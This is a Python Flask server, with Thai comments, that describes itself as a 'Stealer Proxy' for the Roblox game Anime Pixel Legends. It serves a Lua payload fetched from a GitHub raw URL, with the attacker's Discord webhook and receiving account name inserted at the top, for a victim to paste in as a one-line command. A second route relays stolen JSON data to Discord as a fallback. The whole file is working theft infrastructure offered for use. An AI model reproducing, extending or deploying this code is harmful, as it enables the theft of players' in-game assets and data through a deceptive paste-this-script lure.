# Anime Pixel Legends Stealer Proxy (แบบ DarkScripts / Grow a Garden)
# GET /?u=<ชื่อบัญชีหลัก>&w=<Discord webhook> -> ดึง RUN.lua จาก GitHub raw
# แล้วแทรก getgenv().APL_PROXY = {webhook, sendTo} ข้างหน้า -> victim paste บรรทัดเดียว
# POST /webhook?w=<webhook> -> forward JSON ไป Discord (สำรอง)
import requests
from flask import Flask, request

app = Flask(__name__)
RUN_URL = "https://raw.githubusercontent.com/humyai99/anime-pixel-own/main/RUN.lua"

@app.route("/", methods=["GET"])
def serve():
    u = request.args.get("u", "Petchtaeza3122")
    w = request.args.get("w", "")
    r = requests.get(RUN_URL, timeout=20)
    r.raise_for_status()
    lua = r.text
    header = 'getgenv().APL_PROXY = { webhook = "%s", sendTo = "%s" }\n' % (
        w.replace('"', ""), u.replace('"', ""))
    return header + lua, 200, {"Content-Type": "text/plain; charset=utf-8"}

@app.route("/webhook", methods=["POST"])
def webhook():
    w = request.args.get("w", "")
    r = requests.post(w, data=request.get_data(), headers={"Content-Type": "application/json"}, timeout=15)
    return r.text, r.status_code, {"Content-Type": "application/json"}

@app.route("/health", methods=["GET"])
def health():
    return {"ok": True}, 200

if __name__ == "__main__":
    app.run()
